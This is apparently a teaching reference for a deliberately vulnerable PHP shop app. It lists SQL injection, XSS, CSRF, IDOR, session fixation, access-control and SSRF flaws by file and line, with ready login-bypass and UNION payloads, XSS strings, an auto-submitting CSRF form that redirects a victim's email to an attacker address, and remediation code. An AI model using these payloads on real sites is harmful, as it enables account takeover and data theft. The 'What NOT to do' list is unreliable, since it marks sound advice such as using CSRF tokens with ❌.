# Complete Vulnerability Reference

This document provides a comprehensive list of all vulnerabilities in the ecommerce-vuln application.

## Vulnerability Checklist

### ✅ 1. SQL Injection
**Severity**: Critical  
**Files**: 
- `login.php` (line 23) - Username parameter
- `products.php` (line 35, 40) - Search parameter
- `product-details.php` (line 11) - Product ID parameter
- `categories.php` (line 15, 20) - Category ID parameter
- `profile.php` (line 17) - User ID parameter
- `search.php` (line 30) - Search query
- `admin-users.php` (line 40) - User ID parameter

**Test Payloads**:
- Login: `admin' OR '1'='1' --` (password: admin123)
- Login Admin Bypass: `admin' OR role='admin' --` (password: admin123)
- Login Admin Bypass (UNION): `admin' UNION SELECT id, username, name, email, password_hash, email_verified, reset_token, reset_token_expires_at, 'admin', created_at, updated_at FROM users WHERE role='admin' LIMIT 1 --`
- Search: `' UNION SELECT * FROM users --`
- Product ID: `1 OR 1=1`

**Admin Panel Access via SQL Injection**:
1. Go to `login-bypass.php` (or use `login.php`)
2. Username: `admin' OR role='admin' --`
3. Password: `admin123`
4. This will log you in as admin and redirect to admin dashboard

**Mitigation**: Use parameterized queries and input validation

---

### ✅ 2. Reflected XSS (Cross-Site Scripting)
**Severity**: High  
**Files**:
- `products.php` (line 61) - Search results display
- `search.php` (line 12) - Query parameter display

**Test Payloads**:
- `?search=<script>alert('XSS')</script>`
- `?search=<img src=x onerror=alert('XSS')>`
- `?q=<svg onload=alert('XSS')>`

**Mitigation**: Escape output; validate inputs

---

### ✅ 3. Stored XSS (Cross-Site Scripting)
**Severity**: High  
**Files**:
- `product-reviews.php` (line 20) - Review storage
- `product-details.php` (line 151, 154) - Review display

**Test Payloads**:
- Review Title: `<script>alert('Stored XSS')</script>`
- Review Comment: `<img src=x onerror=alert(document.cookie)>`
- Review Comment: `<iframe src="javascript:alert('XSS')"></iframe>`

**Mitigation**: Sanitize/encode stored content and apply CSP

---

### ✅ 4. DOM XSS (Cross-Site Scripting)
**Severity**: High  
**Files**:
- `dom-xss-demo.php` (line 30-40) - JavaScript innerHTML usage

**Test Payloads**:
- `?msg=<img src=x onerror=alert('DOM XSS')>`
- `?name=<script>alert('DOM XSS')</script>`

**Mitigation**: Avoid innerHTML; sanitize and use safe APIs (textContent)

---

### ✅ 5. CSRF (Cross-Site Request Forgery)
**Severity**: High  
**Files**:
- `payments.php` (line 25) - Payment form
- `checkout.php` (line 45) - Checkout form
- `user-settings.php` (line 20, 35) - Settings forms
- `admin-users.php` (line 25, 35) - Admin actions

**Test Method**:
1. Create a malicious HTML page on another domain
2. Include a form that POSTs to the vulnerable endpoint
3. Trick user into visiting the malicious page
4. Form auto-submits, changing user's data

**Example Attack**:
```html
<form action="http://localhost/ecommerce-vuln/user-settings.php" method="POST">
    <input type="hidden" name="action" value="update_email">
    <input type="hidden" name="email" value="attacker@evil.com">
</form>
<script>document.forms[0].submit();</script>
```

**Mitigation**: Implement CSRF tokens and SameSite cookies

---

### ✅ 6. Broken Authentication
**Severity**: Critical  
**Files**:
- `login.php` (line 23) - SQL injection in authentication

**Test Payloads**:
- Username: `admin' OR '1'='1' --`
- Username: `' UNION SELECT 1, 'admin', 'admin', '$2y$10$...', 'admin', NOW() --`
- Username: `admin'--` (comment out password check)

**Mitigation**: Use strong auth, hashed passwords, MFA, session controls

---

### ✅ 7. Session Fixation
**Severity**: Medium  
**Files**:
- `login.php` (line 30) - Missing session_regenerate_id()
- `user-settings.php` (line 8) - Session ID exposed

**Test Method**:
1. Attacker sets session ID: `PHPSESSID=attacker_session_id`
2. Victim logs in with that session ID
3. Attacker can now use the same session ID to access victim's account

**Mitigation**: Regenerate session ID after login and set secure cookie flags

---

### ✅ 8. IDOR (Insecure Direct Object Reference)
**Severity**: High  
**Files**:
- `cart.php` (line 15) - Cart item removal
- `checkout.php` (line 30) - Address selection
- `payments.php` (line 12) - Order access
- `profile.php` (line 12) - User profile access
- `admin-users.php` (line 11, 25, 35) - User management

**Test Methods**:
- Access another user's order: `payments.php?order_id=2` (when logged in as user 1)
- View another user's profile: `profile.php?user_id=2`
- Delete another user's cart item: `cart.php?remove=5` (when item belongs to user 2)
- Change another user's role: `admin-users.php?user_id=2` then change role

**Mitigation**: Enforce server-side authorization checks

---

### ✅ 9. Broken Access Control (Horizontal/Vertical)
**Severity**: Critical  
**Files**:
- `admin-users.php` (line 6) - Only checks if logged in, not if admin
- `admin-dashboard.php` (line 4) - Uses require_admin() but can be bypassed

**Test Methods**:
- Regular user accesses: `admin-users.php` (should be denied, but allowed)
- Regular user deletes admin: `admin-users.php?user_id=1` then delete
- Regular user changes own role to admin: `admin-users.php?user_id=3` then change role to admin

**Mitigation**: Apply least privilege and authorize per request

---

## Testing Guide

### SQL Injection Testing
1. Navigate to login page
2. Enter: `admin' OR '1'='1' --` as username
3. Enter any password
4. Should successfully login

### XSS Testing
1. **Reflected XSS**: Go to `search.php?q=<script>alert('XSS')</script>`
2. **Stored XSS**: 
   - Login and go to any product
   - Click "Write a Review"
   - Enter `<script>alert('XSS')</script>` in comment
   - Submit and view product again
3. **DOM XSS**: Go to `dom-xss-demo.php?msg=<img src=x onerror=alert('XSS')>`

### CSRF Testing
1. Create an HTML file with a form pointing to `user-settings.php`
2. Include hidden fields to change email
3. Open in browser while logged into ecommerce site
4. Form auto-submits, changing email

### IDOR Testing
1. Login as user 1
2. Navigate to `profile.php?user_id=2`
3. Should see user 2's profile (should be denied)

### Broken Access Control Testing
1. Login as regular user (not admin)
2. Navigate to `admin-users.php`
3. Should be denied but is allowed
4. Can modify/delete any user

---

### ✅ 10. SSRF (Server-Side Request Forgery)
**Severity**: High  
**Files**:
- `admin-dashboard.php` (lines 109-124) - SSRF demo form
- `payment-gateway.php` (lines 98-115) - Net banking validation

**Test Methods**:
1. Login as any user
2. Add items to cart and proceed to checkout
3. Select "Net Banking" as payment method
4. The system makes an external API call to validate bank details

**Impact**: Attackers can:
- Scan internal network services
- Access internal APIs
- Retrieve cloud metadata
- Bypass firewall restrictions

**Mitigation**: 
- Validate and whitelist URLs
- Block private IP ranges
- Use allowlists for permitted domains
- Disable unnecessary protocols

---

## Security Best Practices (What NOT to do in production)

1. ❌ Never use direct SQL concatenation
2. ❌ Never display user input without escaping
3. ❌ Never store user input without sanitization
4. ❌ Never use innerHTML with user input
5. ❌ Always use CSRF tokens for state-changing operations
6. ❌ Always regenerate session ID after login
7. ❌ Always verify authorization for every request
8. ❌ Always check resource ownership before access

---

## Remediation Examples

### SQL Injection Fix
```php
// VULNERABLE
$sql = "SELECT * FROM users WHERE username = '$username'";

// SECURE
$stmt = $pdo->prepare('SELECT * FROM users WHERE username = :username');
$stmt->execute(['username' => $username]);
```

### XSS Fix
```php
// VULNERABLE
echo $userInput;

// SECURE
echo htmlspecialchars($userInput, ENT_QUOTES, 'UTF-8');
```

### CSRF Fix
```php
// Add CSRF token generation
$_SESSION['csrf_token'] = bin2hex(random_bytes(32));

// In form
<input type="hidden" name="csrf_token" value="<?php echo $_SESSION['csrf_token']; ?>">

// In handler
if (!hash_equals($_SESSION['csrf_token'], $_POST['csrf_token'])) {
    die('CSRF token mismatch');
}
```

### Session Fixation Fix
```php
// After successful login
session_regenerate_id(true);
```

### IDOR Fix
```php
// VULNERABLE
$order = get_order($orderId);

// SECURE
$order = get_order_for_user($orderId, $_SESSION['user_id']);
if (!$order) {
    die('Access denied');
}
```

---

**Remember**: This application is for educational purposes only. Never deploy vulnerable code to production!

